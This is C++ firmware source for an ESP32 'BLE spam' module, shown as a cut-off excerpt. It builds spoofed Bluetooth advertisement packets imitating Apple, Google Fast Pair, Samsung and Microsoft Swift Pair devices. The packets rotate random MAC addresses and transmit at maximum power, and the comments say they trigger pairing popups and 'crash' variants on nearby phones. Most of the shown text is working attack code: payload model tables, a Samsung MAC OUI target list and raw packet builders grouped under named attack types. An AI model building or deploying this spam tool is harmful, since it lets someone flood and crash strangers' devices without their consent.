/**
 * ble_spam.cpp — BLE Spam Module for Bruce Firmware
 *
 * Original BLE spam implementation by Bruce/EA7KDO.
 *
 * Major improvements by Doominator1 (https://github.com/Doominator1):
 *   - Unified spam UI with per-device selection, configurable adv/gap timing,
 *     TX power control, MAC randomisation frequency selector, and live pkt/s stats
 *   - Eliminated BLE stack deinit/init on MAC rotation — fixes crashes at tight intervals
 *   - xorshift64* PRNG for fast MAC generation without hardware RNG overhead
 *   - Watchdog reset in run loop for stability at tight intervals
 *   - BLE Beacon spam, Swift Pair presets + persistent custom name lists
 *   - Random/All added to Apple Pairing, Apple Action, Android, Samsung, Windows menus
 *   - Config persistence across reboots via Preferences
 *
 * Packet improvements merged from MarlinSchuck (https://github.com/MarlinSchuck):
 *   - Apple Continuity dynamic random fields matching Flipper Zero reference —
 *     triggers iOS popups where static payloads failed (ProximityPair, NearbyAction,
 *     CustomCrash variants)
 *   - Samsung EasySetup Galaxy Buds packet (previously only Watch was present)
 *   - Expanded Google FastPair model list (75+ models)
 *
 * Additional improvements by Ninja-jr (https://github.com/Ninja-jr):
 *   - Samsung device detection by MAC OUI for automatic FastPair selection
 *   - Smart Android spam: uses Samsung FastPair on Samsung devices, Google FastPair on others
 *   - Enhanced Apple Spam with iCloud binding spoofing (separate PR)
 *   - MAC randomization every packet for Apple Spam (same strategy as Samsung)
 *   - Single BLE stack initialization in Apple Spam (no deinit/init per packet)
 */

#include "ble_spam.h"
#include "ble_p4_compat.h"
#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/radio_mem.h"
#include "core/sd_functions.h"
#include "core/utils.h"
#include "modules/wifi/deauther.h" // deauthThermalGuard()
#ifdef CONFIG_BT_NIMBLE_ENABLED
#include "esp_mac.h"
#if __has_include("host/ble_hs.h")
#include "host/ble_hs.h"
#define HAS_BLE_HS_H 1
#endif
#elif defined(CONFIG_BT_BLUEDROID_ENABLED)
#include "esp_gap_ble_api.h"
#endif
#include "esp_task_wdt.h"
#include <globals.h>
#if __has_include(<Preferences.h>)
#include <Preferences.h>
#define BLE_SPAM_HAS_PREFERENCES 1
#endif
#if defined(CONFIG_IDF_TARGET_ESP32C3) || defined(CONFIG_IDF_TARGET_ESP32C2) ||                              \
    defined(CONFIG_IDF_TARGET_ESP32S3)
#define MAX_TX_POWER ESP_PWR_LVL_P21
#elif defined(CONFIG_IDF_TARGET_ESP32H2) || defined(CONFIG_IDF_TARGET_ESP32C6) ||                            \
    defined(CONFIG_IDF_TARGET_ESP32C5)
#define MAX_TX_POWER ESP_PWR_LVL_P20
#else
#define MAX_TX_POWER ESP_PWR_LVL_P9
#endif

// ============================================================================
// Samsung Device Detection (Ninja-jr)
// ============================================================================
// Samsung MAC OUIs (first 3 bytes of MAC address)
// Used to automatically select the correct FastPair type:
// - Samsung FastPair for Samsung devices
// - Google FastPair for all other Android devices
// ============================================================================

static const char *SAMSUNG_MAC_OUIS[] = {
    "00:02:78", "00:21:19", "00:26:37", "20:64:32", "38:AA:3C", "50:CC:F8",
    "5C:0A:5B", "5C:A3:9D", "78:D6:F0", "84:0B:2D", "90:18:7C", "98:0C:82",
    "A0:0B:BA", "A8:CA:B9", "B4:07:F9", "CC:3A:61", "DC:71:44", "FC:1F:19",
    "04:D6:AA", "08:C5:E1", "14:49:E0", "24:18:1D", "28:C2:1F", "2C:0E:3D",
    "30:07:4D", "30:AB:6A", "34:23:BA", "40:0E:85", "40:E9:9B", "4C:66:41",
    "54:88:0E", "6C:C7:EC", "84:38:38", "88:32:9B", "8C:B8:4A", "8C:F5:A3",
    "A8:DB:03", "AC:5F:3E", "B4:79:A7", "BC:8C:CD", "C0:97:27", "C0:BD:D1",
    "C8:BA:94", "D0:22:BE", "D0:25:44", "E8:50:8B", "EC:1F:72", "EC:9B:F3",
    "F0:25:B7", "F4:02:28", "F4:09:D8", "F8:04:2E",
    "00:00:F0", "00:07:AB", "00:12:47", "00:12:FB", "00:13:77", "00:15:99",
    "00:15:B9", "00:16:32", "00:16:6B", "00:16:6C", "00:16:DB", "00:17:C9",
    "00:17:D5", "00:18:AF", "00:1A:8A", "00:1B:98", "00:1C:43", "00:1D:25",
    "00:1D:F6", "00:1E:7D", "00:1E:E1", "00:1E:E2", "00:1F:CC", "00:1F:CD",
    "00:21:4C", "00:21:D1", "00:21:D2", "00:23:39", "00:23:3A", "00:23:99",
    "00:23:C2", "00:23:D6", "00:23:D7", "00:24:54", "00:24:90", "00:24:91",
    "00:24:E9", "00:25:66", "00:25:67", "00:26:5D", "00:26:5F", "00:6F:64",
    "00:73:E0", "00:7C:2D", "00:87:01", "00:B5:D0", "00:BF:61", "00:C3:F4",
    "00:E0:64", "00:E3:B2", "00:F4:6F", "00:FA:21",
    "04:18:0F", "04:1B:BA", "04:29:2E", "04:B1:A1", "04:B4:29", "04:B9:E3",
    "04:BA:8D", "04:BD:BF", "04:FE:31",
    "08:08:C2", "08:21:EF", "08:37:3D", "08:3D:88", "08:78:08", "08:8C:2C",
    "08:AE:D6", "08:BF:A0", "08:D4:2B", "08:EC:A9", "08:EE:8B", "08:FC:88",
    "08:FD:0E",
    "0C:02:BD", "0C:14:20", "0C:2F:B0", "0C:71:5D", "0C:89:10", "0C:8D:CA",
    "0C:A8:A7", "0C:B3:19", "0C:DF:A4", "0C:E0:DC",
    "10:07:B6", "10:1D:C0", "10:29:AB", "10:2B:41", "10:30:47", "10:39:17",
    "10:3B:59", "10:77:B1", "10:89:FB", "10:8E:E0", "10:92:66", "10:D3:8A",
    "10:D5:42", "10:E4:C2", "10:EC:81",
    "14:01:52", "14:1F:78", "14:32:D1", "14:56:8E", "14:89:FD", "14:96:E5",
    "14:9F:3C", "14:A3:64", "14:B4:84", "14:BB:6E", "14:F4:2A",
    "18:16:C9", "18:19:D6", "18:1E:B0", "18:21:95", "18:22:7E", "18:26:54",
    "18:26:66", "18:3A:2D", "18:3F:47", "18:46:17", "18:4E:16", "18:4E:CB",
    "18:54:CF", "18:5B:B3", "18:67:B0", "18:69:D4", "18:83:31", "18:89:5B",
    "18:AB:1D", "18:CE:94", "18:E2:C2",
    "1C:23:2C", "1C:3A:DE", "1C:5A:3E", "1C:62:B8", "1C:66:AA", "1C:76:F2",
    "1C:86:9A", "1C:AF:05", "1C:AF:4A", "1C:E5:7F", "1C:E6:1D", "1C:F8:D0",
    "20:13:E0", "20:2D:07", "20:32:6C", "20:55:31", "20:5E:F7", "20:6E:9C",
    "20:D3:90", "20:D5:BF", "20:DB:AB",
    "24:09:35", "24:11:53", "24:4B:03", "24:4B:81", "24:5A:B5", "24:68:B0",
    "24:92:0E", "24:C6:13", "24:C6:96", "24:DB:ED", "24:F0:D3", "24:F5:AA",
    "24:FC:E5",
    "28:02:D8", "28:27:BF", "28:39:5E", "28:3D:C2", "28:83:35", "28:98:7B",
    "28:BA:B5", "28:CC:01",
    "2C:15:BF", "2C:40:53", "2C:44:01", "2C:99:75", "2C:AE:2B", "2C:BA:BA",
    "30:19:66", "30:6A:85", "30:74:67", "30:96:FB", "30:C7:AE", "30:CB:F8",
    "30:CD:A7", "30:D5:87", "30:D6:C9",
    "34:14:5F", "34:2D:0D", "34:31:11", "34:82:C5", "34:8A:7B", "34:AA:8B",
    "34:BE:00", "34:C3:AC", "34:F0:43",
    "38:01:95", "38:0A:94", "38:0B:40", "38:16:D1", "38:2D:D1", "38:2D:E8",
    "38:68:A4", "38:6A:77", "38:8A:06", "38:8F:30", "38:94:96", "38:9A:F6",
    "38:D4:0B", "38:EC:E4",
    "3C:05:18", "3C:19:5E", "3C:20:F6", "3C:57:6C", "3C:5A:37", "3C:62:00",
    "3C:8B:FE", "3C:A1:0D", "3C:BB:FD", "3C:DC:BC", "3C:F7:A4",
    "40:11:C3", "40:16:3B", "40:35:E6", "40:5E:F6", "40:D3:AE",
    "44:16:FA", "44:4E:1A", "44:5C:E9", "44:6D:6C", "44:78:3E", "44:EA:30",
    "44:F4:59",
    "48:13:7E", "48:27:EA", "48:44:F7", "48:49:C7", "48:51:69", "48:61:EE",
    "48:79:4D", "48:9D:D1", "48:BC:E1", "48:C7:96",
    "4C:2E:5E", "4C:3C:16", "4C:66:A6", "4C:A5:6D", "4C:BC:A5", "4C:C9:5E",
    "4C:DD:31",
    "50:01:BB", "50:32:75", "50:3D:A1", "50:49:B0", "50:50:A4", "50:56:BF",
    "50:77:05", "50:85:69", "50:92:B9", "50:9E:A7", "50:A4:C8", "50:B7:C3",
    "50:C8:E5", "50:F0:D3", "50:F5:20", "50:FC:9F",
    "54:21:9D", "54:3A:D6", "54:40:AD", "54:44:A3", "54:92:BE", "54:9B:12",
    "54:B8:02", "54:BD:79", "54:D1:7D", "54:F2:01", "54:FA:3E", "54:FC:F0",
    "58:20:71", "58:A6:39", "58:B1:0F", "58:C3:8B", "58:C5:CB",
    "5C:10:C5", "5C:2E:59", "5C:3C:27", "5C:49:7D", "5C:51:81", "5C:86:5C",
    "5C:99:60", "5C:AC:3D", "5C:C1:D7", "5C:CB:99", "5C:E8:EB", "5C:ED:F4",
    "5C:F6:DC",
    "60:3A:AF", "60:68:4E", "60:6B:BD", "60:77:E2", "60:8E:08", "60:8F:5C",
    "60:A1:0A", "60:A4:D0", "60:AF:6D", "60:C5:AD", "60:D0:A9", "60:FF:12",
    "64:03:7F", "64:07:F6", "64:17:CD", "64:1B:2F", "64:1C:AE", "64:1C:B0",
    "64:5D:F4", "64:6C:B2", "64:77:91", "64:7B:CE", "64:89:F1", "64:B3:10",
    "64:B5:F2", "64:B8:53", "64:D0:D6", "64:E7:D8",
    "68:05:71", "68:27:37", "68:48:98", "68:4A:E9", "68:5A:CF", "68:72:C3",
    "68:7D:6B", "68:BF:C4", "68:E7:C2", "68:EB:AE", "68:FC:CA",
    "6C:00:6B", "6C:2F:2C", "6C:2F:8A", "6C:55:63", "6C:70:CB", "6C:83:36",
    "6C:AC:C2", "6C:B7:F4", "6C:DD:BC", "6C:F3:73",
    "70:09:71", "70:1F:3C", "70:28:8B", "70:2A:D5", "70:5A:AC", "70:B1:3D",
    "70:CE:8C", "70:F9:27", "70:FD:46",
    "74:19:0A", "74:45:8A", "74:9E:F5", "74:EB:80",
    "78:00:9E", "78:1F:DB", "78:23:27", "78:25:AD", "78:37:16", "78:40:E4",
    "78:46:D4", "78:47:1D", "78:52:1A", "78:59:5E", "78:9E:D0", "78:A8:73",
    "78:AB:BB", "78:BD:BC", "78:C3:E9", "78:F2:38", "78:F7:BE",
    "7C:0A:3F", "7C:0B:C6", "7C:1C:68", "7C:23:02", "7C:2E:DD", "7C:38:AD",
    "7C:64:56", "7C:78:7E", "7C:89:56", "7C:8B:B5", "7C:91:22", "7C:C2:25",
    "7C:F8:54", "7C:F9:0E",
    "80:07:94", "80:18:A7", "80:19:70", "80:20:FD", "80:31:F0", "80:39:8C",
    "80:47:86", "80:4E:70", "80:4E:81", "80:54:9C", "80:57:19", "80:65:6D",
    "80:7B:3E", "80:86:D9", "80:8A:BD", "80:9F:F5", "80:CE:B9",
    "84:11:9E", "84:22:89", "84:25:19", "84:25:DB", "84:2E:27", "84:37:D5",
    "84:51:81", "84:55:A5", "84:5F:04", "84:98:66", "84:A4:66", "84:B5:41",
    "84:C0:EF",
    "88:29:9C", "88:75:98", "88:83:22", "88:9B:39", "88:9F:6F", "88:A3:03",
    "88:AD:D2", "88:BD:45",
    "8C:1A:BF", "8C:6A:3B", "8C:71:F8", "8C:77:12", "8C:79:F5", "8C:83:E1",
    "8C:B0:E9", "8C:BF:A6", "8C:C8:CD", "8C:DE:E6", "8C:E5:C0", "8C:EA:48",
    "90:00:DB", "90:06:28", "90:63:3B", "90:81:75", "90:97:F3", "90:B1:44",
    "90:B6:22", "90:EE:C7", "90:F1:AA",
    "94:01:C2", "94:2D:DC", "94:35:0A", "94:51:03", "94:52:44", "94:63:D1",
    "94:76:B7", "94:7B:E7", "94:8B:C1", "94:B1:0A", "94:D7:71", "94:E1:29",
    "98:06:3C", "98:0D:6F", "98:1D:FA", "98:2D:68", "98:39:8E", "98:52:B1",
    "98:80:EE", "98:83:89", "98:B0:8B", "98:B8:BC", "98:D7:42",
    "9C:02:98", "9C:25:95", "9C:2A:83", "9C:2E:7A", "9C:3A:AF", "9C:5F:B0",
    "9C:65:B0", "9C:73:B1", "9C:8C:6E", "9C:A5:13", "9C:D3:5B", "9C:E0:63",
    "9C:E6:E7",
    "A0:07:98", "A0:10:81", "A0:21:95", "A0:27:B6", "A0:60:90", "A0:75:91",
    "A0:82:1F", "A0:AC:69", "A0:B4:A5", "A0:CB:FD", "A0:D0:5B", "A0:D7:22",
    "A0:D7:F3",
    "A4:07:B6", "A4:30:7A", "A4:6C:F1", "A4:75:B9", "A4:84:31", "A4:9A:58",
    "A4:9D:DD", "A4:C6:9A", "A4:D9:90", "A4:EB:D3",
    "A8:06:00", "A8:16:D0", "A8:2B:B9", "A8:30:BC", "A8:34:6A", "A8:4B:4D",
    "A8:51:5B", "A8:76:50", "A8:79:8D", "A8:7C:01", "A8:81:95", "A8:87:B3",
    "A8:9F:BA", "A8:F2:74",
    "AC:1E:92", "AC:36:13", "AC:5A:14", "AC:6C:90", "AC:80:FB", "AC:AF:B9",
    "AC:C3:3A", "AC:EE:9E",
    "B0:47:BF", "B0:4A:6A", "B0:6F:E0", "B0:99:D7", "B0:C4:E7", "B0:C5:59",
    "B0:D0:9C", "B0:DF:3A", "B0:E4:5C", "B0:EC:71",
    "B4:0B:1D", "B4:1A:1D", "B4:3A:28", "B4:40:DC", "B4:62:93", "B4:70:64",
    "B4:74:43", "B4:9D:02", "B4:BF:F6", "B4:CE:40", "B4:EF:39",
    "B8:57:D8", "B8:5A:73", "B8:5E:7B", "B8:6C:E8", "B8:B4:09", "B8:BB:AF",
    "B8:BC:5B", "B8:C6:8E", "B8:D9:CE",
    "BC:10:7B", "BC:14:85", "BC:20:A4", "BC:32:B2", "BC:44:86", "BC:45:5B",
    "BC:47:60", "BC:52:74", "BC:54:51", "BC:72:B1", "BC:76:5E", "BC:79:AD",
    "BC:7A:BF", "BC:7E:8B", "BC:85:1F", "BC:93:07", "BC:A5:8B", "BC:B1:F3",
    "BC:D1:1F", "BC:E6:3F", "BC:F7:30",
    "C0:11:73", "C0:17:4D", "C0:23:8D", "C0:3D:03", "C0:48:E6", "C0:65:99",
    "C0:87:EB", "C0:89:97", "C0:BD:C8", "C0:D2:DD", "C0:D3:C0", "C0:DC:DA",
    "C4:18:E9", "C4:1C:07", "C4:42:02", "C4:50:06", "C4:57:6E", "C4:5D:83",
    "C4:62:EA", "C4:73:1E", "C4:7D:9F", "C4:88:E5", "C4:93:D9", "C4:AE:12",
    "C8:12:0B", "C8:14:79", "C8:19:F7", "C8:38:70", "C8:41:8A", "C8:51:42",
    "C8:7E:75", "C8:90:8A", "C8:A6:EF", "C8:A8:23", "C8:BD:4D", "C8:BD:69",
    "C8:D7:B0",
    "CC:05:1B", "CC:07:AB", "CC:21:19", "CC:46:4E", "CC:6E:A4", "CC:B1:1A",
    "CC:E6:86", "CC:F8:26", "CC:F9:E8", "CC:FE:3C",
    "D0:03:DF", "D0:04:B0", "D0:17:6A", "D0:1B:49", "D0:31:69", "D0:39:FA",
    "D0:59:E4", "D0:66:7B", "D0:7F:A0", "D0:87:E2", "D0:B1:28", "D0:C1:B1",
    "D0:C2:4E", "D0:D0:03", "D0:DF:C7", "D0:FC:CC",
    "D4:11:A3", "D4:7A:E2", "D4:87:D8", "D4:88:90", "D4:8A:39", "D4:9D:C0",
    "D4:AE:05", "D4:E6:B7", "D4:E8:B2",
    "D8:08:31", "D8:0B:9A", "D8:31:CF", "D8:55:75", "D8:57:EF", "D8:5B:2A",
    "D8:68:A0", "D8:68:C3", "D8:90:E8", "D8:A3:5C", "D8:C4:E9", "D8:E0:E1",
    "DC:44:B6", "DC:66:72", "DC:69:E2", "DC:74:A8", "DC:89:83", "DC:CC:E6",
    "DC:CF:96", "DC:DC:E2", "DC:F7:56",
    "E0:03:6B", "E0:99:71", "E0:9D:13", "E0:AA:96", "E0:C3:77", "E0:CB:EE",
    "E0:D0:83", "E0:DB:10",
    "E4:12:1D", "E4:32:CB", "E4:40:E2", "E4:58:B8", "E4:58:E7", "E4:5D:75",
    "E4:7C:F9", "E4:7D:BD", "E4:92:FB", "E4:B0:21", "E4:E0:C5", "E4:EC:E8",
    "E4:F3:C4", "E4:F8:EF", "E4:FA:ED",
    "E8:03:9A", "E8:11:32", "E8:3A:12", "E8:4E:84", "E8:6D:CB", "E8:7F:6B",
    "E8:93:09", "E8:AA:CB", "E8:B4:C8", "E8:E5:D6",
    "EC:10:7B", "EC:7C:B6", "EC:AA:25", "EC:E0:9B",
    "F0:08:F1", "F0:39:65", "F0:5A:09", "F0:5B:7B", "F0:65:AE", "F0:6B:CA",
    "F0:70:4F", "F0:72:8C", "F0:8A:76", "F0:CD:31", "F0:E7:7E", "F0:EE:10",
    "F0:F5:64",
    "F4:0E:22", "F4:2B:8C", "F4:42:8F", "F4:71:90", "F4:7B:5E", "F4:7D:EF",
    "F4:9F:54", "F4:C2:48", "F4:D9:FB", "F4:F3:09", "F4:FE:FB",
    "F8:3F:51", "F8:4E:58", "F8:5B:6E", "F8:77:B8", "F8:84:F2", "F8:8F:07",
    "F8:D0:BD", "F8:E6:1A", "F8:F1:E6",
    "FC:03:9F", "FC:19:10", "FC:42:03", "FC:64:3A", "FC:8F:90", "FC:A1:3E",
    "FC:A6:21", "FC:AA:B6", "FC:C7:34", "FC:DE:90", "FC:F1:36",
    "00:72:04", "08:15:2F", "44:8F:17",
    "00:25:38", "18:BF:B3",
    "FA:63:E1",
    "00:0D:AE",
    "74:5F:00",
    "00:09:18",
    "00:0D:E5",
    "FC:00:12"
};

static int SAMSUNG_MAC_OUIS_COUNT = sizeof(SAMSUNG_MAC_OUIS) / sizeof(SAMSUNG_MAC_OUIS[0]);

static bool isSamsungDevice(const String &mac) {
    for (int i = 0; i < SAMSUNG_MAC_OUIS_COUNT; i++) {
        if (mac.startsWith(SAMSUNG_MAC_OUIS[i])) return true;
    }
    return false;
}

struct WatchModel {
    uint8_t value;
};
struct DeviceType {
    uint32_t value;
};

enum EBLEPayloadType { Microsoft, Samsung, Google };

// Apple Continuity — Nearby Action type codes
static const uint8_t continuity_na_actions[] = {
    0x13,
    0x24,
    0x05,
    0x27,
    0x20,
    0x19,
    0x1E,
    0x09,
    0x2F,
    0x02,
    0x0B,
    0x01,
    0x06,
    0x0D,
    0x2B,
};
static const int continuity_na_actions_count =
    sizeof(continuity_na_actions) / sizeof(continuity_na_actions[0]);

// ============================================================================
// Google Fast Pair — 3-byte model codes
// Expanded list (Doominator1 original + MarlinSchuck additions, deduped)
// Each triggers "New device nearby" Fast Pair popup on Android
// ============================================================================
const DeviceType android_models[] = {
    {0x0001F0}, {0x000047}, {0x470000}, {0x00000A}, {0x0A0000}, {0x00000B}, {0x0B0000}, {0x00000D},
    {0x000007}, {0x070000}, {0x000009}, {0x090000}, {0x000048}, {0x001000}, {0x00B727}, {0x01E5CE},
    {0x0200F0}, {0x00F7D4}, {0xF00002}, {0xF00400}, {0x1E89A7}, {0x0577B1}, {0x05A9BC}, {0xCD8256},
    {0x0000F0}, {0xF00000}, {0x821F66}, {0xF52494}, {0x718FA4}, {0x0002F0}, {0x92BBBD}, {0x000006},
    {0x060000}, {0xD446A7}, {0x2D7A23}, {0x038B91}, {0x02F637}, {0x02D886}, {0xF00001}, {0xF00201},
    {0xF00209}, {0xF00205}, {0xF00305}, {0xF00E97}, {0x04ACFC}, {0x04AA91}, {0x04AFB8}, {0x05A963},
    {0x05AA91}, {0x05C452}, {0x05C95C}, {0x0602F0}, {0x0603F0}, {0x1E8B18}, {0x1E955B}, {0x06AE20},
    {0x06C197}, {0x06C95C}, {0x06D8FC}, {0x0744B6}, {0x07A41C}, {0x07C95C}, {0x07F426}, {0x0102F0},
    {0x054B2D}, {0x0660D7}, {0x0103F0}, {0x0903F0}, {0x9ADB11}, {0x8B66AB}, {0xD99CA1}, {0x77FF67},
    {0xAA187F}, {0xDCE9EA}, {0x87B25F}, {0x1448C9}, {0x13B39D}, {0x7C6CDB}, {0x005EF9}, {0xE2106F},
    {0xB37A62}, {0x92ADC9}
};
int android_models_count = sizeof(android_models) / sizeof(android_models[0]);

// ============================================================================
// Samsung EasySetup — Galaxy Watch + Galaxy Buds models
// ============================================================================

// Galaxy Watch — single byte model selector, ported from the current Flipper
// Zero ble_spam app's samsung_watches table.
// Triggers "Galaxy Watch detected" pairing popup on Samsung Android devices
const WatchModel watch_models[] = {
    {0x1A}, {0x01}, {0x02}, {0x03}, {0x04}, {0x05}, {0x06}, {0x07}, {0x08}, {0x09}, {0x0A}, {0x0B},
    {0x0C}, {0x11}, {0x12}, {0x13}, {0x14}, {0x15}, {0x16}, {0x17}, {0x18}, {0x1B}, {0x1C}, {0x1D},
    {0x1E}, {0x20}, {0x21}, {0x22}, {0x23}, {0x24}, {0x25}, {0x26}, {0x27}, {0x28}, {0x29}, {0x2A},
    {0x30}, {0x31}, {0x32}, {0x33}, {0x34}, {0x35}, {0x40}, {0x41}, {0x42}, {0x60}, {0x61}, {0x62},
};
static const int watch_models_count = sizeof(watch_models) / sizeof(watch_models[0]);

// Galaxy Buds — 3-byte RGB color codes, ported from the current Flipper Zero
// ble_spam app's samsung_buds table.
// Triggers "Galaxy Buds detected" pairing popup on Samsung Android devices
static const uint32_t samsung_buds_models[] = {
    0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C, 0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C, 0xB8B905, 0xEAAA17,
    0xD30704, 0x9DB006, 0x101F1A, 0x859608, 0x8E4503, 0x2C6740, 0x3F6718, 0x42C519, 0xAE073A, 0x011716,
    0x123456, 0x654321, 0x789ABC, 0xDEF123, 0x456789, 0xABC123, 0x321654, 0x987654, 0x654987, 0x321987,
};
static const int samsung_buds_count = sizeof(samsung_buds_models) / sizeof(samsung_buds_models[0]);

char randomNameBuffer[32];

const char *generateRandomName() {
    const char *charset = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    int len = rand() % 10 + 1;
    if (len > 31) len = 31;
    for (int i = 0; i < len; ++i) { randomNameBuffer[i] = charset[rand() % strlen(charset)]; }
    randomNameBuffer[len] = '\0';
    return randomNameBuffer;
}

void generateRandomMac(uint8_t *mac) {
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xFE) | 0x02;
}

BLEAdvertising *pAdvertising;

BLEAdvertisementData GetUniversalAdvertisementData(EBLEPayloadType Type, const String &customName = "") {
    BLEAdvertisementData AdvData = BLEAdvertisementData();
    uint8_t *AdvData_Raw = nullptr;
    uint8_t i = 0;

    switch (Type) {
        case Microsoft: {
            const char *Name;
            uint8_t name_len;

            if (customName.length() > 0) {
                Name = customName.c_str();
                name_len = customName.length();
            } else {
                Name = generateRandomName();
                name_len = strlen(Name);
            }
            // The manufacturer-data element built below is 7+name_len bytes, and the
            // caller always adds a 3-byte Flags element on top (see setFlags() calls
            // after GetUniversalAdvertisementData() for Microsoft). Clamp so the two
            // together never exceed the 31-byte legacy adv payload limit.
            if (name_len > 21) name_len = 21;

            uint8_t AdvData_Raw_Local[7 + 31];
            AdvData_Raw = AdvData_Raw_Local;
            AdvData_Raw[i++] = 6 + name_len;
            AdvData_Raw[i++] = 0xFF;
            AdvData_Raw[i++] = 0x06;
            AdvData_Raw[i++] = 0x00;
            AdvData_Raw[i++] = 0x03;
            AdvData_Raw[i++] = 0x00;
            AdvData_Raw[i++] = 0x80;
            memcpy(&AdvData_Raw[i], Name, name_len);
            i += name_len;
            AdvData.addData(AdvData_Raw, 7 + name_len);
            break;
        }
        case Samsung: {
            BLEAdvertisementData AdvData = BLEAdvertisementData();
            if (random(2) == 0) {
                // Galaxy Watch packet
                uint8_t model = watch_models[random(watch_models_count)].value;
                uint8_t Samsung_Data[15] = {
                    0x0E,
                    0xFF,
                    0x75,
                    0x00,
                    0x01,
                    0x00,
                    0x02,
                    0x00,
                    0x01,
                    0x01,
                    0xFF,
                    0x00,
                    0x00,
                    0x43,
                    (uint8_t)((model >> 0x00) & 0xFF)
                };
                AdvData.addData(Samsung_Data, 15);
                AdvData.setFlags(0x06);
            } else {
                // Galaxy Buds packet (MarlinSchuck)
                uint32_t model = samsung_buds_models[random(samsung_buds_count)];
                uint8_t Buds_Data[31];
                uint8_t bi = 0;
                Buds_Data[bi++] = 27;
                Buds_Data[bi++] = 0xFF;
                Buds_Data[bi++] = 0x75;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x42;
                Buds_Data[bi++] = 0x09;
                Buds_Data[bi++] = 0x81;
                Buds_Data[bi++] = 0x02;
                Buds_Data[bi++] = 0x14;
                Buds_Data[bi++] = 0x15;
                Buds_Data[bi++] = 0x03;
                Buds_Data[bi++] = 0x21;
                Buds_Data[bi++] = 0x01;
                Buds_Data[bi++] = 0x09;
                Buds_Data[bi++] = (model >> 16) & 0xFF;
                Buds_Data[bi++] = (model >> 8) & 0xFF;
                Buds_Data[bi++] = 0x01;
                Buds_Data[bi++] = model & 0xFF;
                Buds_Data[bi++] = 0x06;
                Buds_Data[bi++] = 0x3C;
                Buds_Data[bi++] = 0x94;
                Buds_Data[bi++] = 0x8E;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0x00;
                Buds_Data[bi++] = 0xC7;
                Buds_Data[bi++] = 0x00;
                // Trailing truncated record (length=0x10 claimed, only 2 data
                // bytes present) — ported from the Flipper Zero ble_spam app.
                // Real Galaxy Buds advertise this stub second record; without
                // it Samsung's scanner doesn't recognize the packet.
                Buds_Data[bi++] = 0x10;
                Buds_Data[bi++] = 0xFF;
                Buds_Data[bi++] = 0x75;
                AdvData.addData(Buds_Data, bi);
                // Buds_Data already fills the full 31-byte legacy adv payload;
                // there's no room left for a Flags AD element, so don't add one
                // here (setFlags would just fail with "Data length exceeded").
            }
            return AdvData;
        }
        case Google: {
            const uint32_t model = android_models[rand() % android_models_count].value;
            uint8_t Google_Data[14] = {
                0x03,
                0x03,
                0x2C,
                0xFE,
                0x06,
                0x16,
                0x2C,
                0xFE,
                (uint8_t)((model >> 0x10) & 0xFF),
                (uint8_t)((model >> 0x08) & 0xFF),
                (uint8_t)((model >> 0x00) & 0xFF),
                0x02,
                0x0A,
                (uint8_t)((rand() % 120) - 100)
            };
            AdvData.addData(Google_Data, 14);
            break;
        }
        default: {
            Serial.println("Please Provide a Company Type");
            break;
        }
    }

    return AdvData;
}

// ============================================================================
// iBeacon - FIXED: Proper button handling + stack init/deinit
// ============================================================================

void ibeacon(const char *DeviceName, const char *BEACON_UUID, int ManufacturerId) {
    // CRITICAL: Clear any pending button presses before starting
    delay(50);
    while (check(AnyKeyPress)) { vTaskDelay(10 / portTICK_PERIOD_MS); }
    // Reset all button states
    SelPress = false;
    EscPress = false;
    PrevPress = false;
    NextPress = false;
    AnyKeyPress = false;

    uint8_t macAddr[6];
    generateRandomMac(macAddr);
    esp_iface_mac_addr_set(macAddr, ESP_MAC_BT);

    // Same DMA-memory guard as bleSpamInitAdvertiser: a half-initialized
    // controller crashes on the first advertisement call
    if (!radioHasMemForBle()) {
        displayError("Low RAM: free WiFi/SD first", true);
        return;
    }

    // FIX: Always init - if already init'd, it's a no-op
    // This handles the case where another module deinit'd the stack
    BLEDevice::init(DeviceName);
    vTaskDelay(5 / portTICK_PERIOD_MS);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, MAX_TX_POWER);

    NimBLEBeacon myBeacon;
    myBeacon.setManufacturerId(0x4c00);
    myBeacon.setMajor(5);
    myBeacon.setMinor(88);
    myBeacon.setSignalPower(0xc5);
    myBeacon.setProximityUUID(BLEUUID(BEACON_UUID));

    pAdvertising = BLEDevice::getAdvertising();
    BLEAdvertisementData advertisementData = BLEAdvertisementData();
    advertisementData.setFlags(0x1A);
    advertisementData.setManufacturerData(myBeacon.getData());
    pAdvertising->setAdvertisementData(advertisementData);

    drawMainBorderWithTitle("iBeacon");
    padprintln("");
    padprintln("UUID:" + String(BEACON_UUID));
    padprintln("");
    padprintln("Press Any key to STOP.");

    // Main loop - with proper button handling
    bool running = true;
    while (running) {
        pAdvertising->start();
        Serial.println("Advertising started...");

        // Check for button press with debounce
        for (int i = 0; i < 20; i++) {
            vTaskDelay(1 / portTICK_PERIOD_MS);
            if (check(AnyKeyPress) || check(EscPress) || check(SelPress)) {
                running = false;
                break;
            }
        }

        pAdvertising->stop();
        vTaskDelay(5 / portTICK_PERIOD_MS);
        Serial.println("Advertising stop");
    }

    // Deinit the BLE stack - self-contained module
    BLEDevice::deinit();
    Serial.println("[iBeacon] BLE stack deinitialized");
}

// ============================================================================
// BLE Spam Attack Types and Configuration
// ============================================================================

enum BleSpamAttackType {
    BLE_SPAM_ATTACK_APPLE_PAIRING,
    BLE_SPAM_ATTACK_APPLE_ACTION,
    BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE,
    BLE_SPAM_ATTACK_ANDROID_ALERT,
    BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR,
    BLE_SPAM_ATTACK_SAMSUNG,
    BLE_SPAM_ATTACK_BLE_BEACON,
    BLE_SPAM_ATTACK_RANDOM_ALL
};

#define BLE_SPAM_MAX_CUSTOM_NAMES 20

static std::vector<String> bleSpamLoadCustomNames(const char *ns) {
    std::vector<String> names;
#if defined(BLE_SPAM_HAS_PREFERENCES)
    Preferences prefs;
    if (prefs.begin(ns, true)) {
        uint8_t count = prefs.getUChar("count", 0);
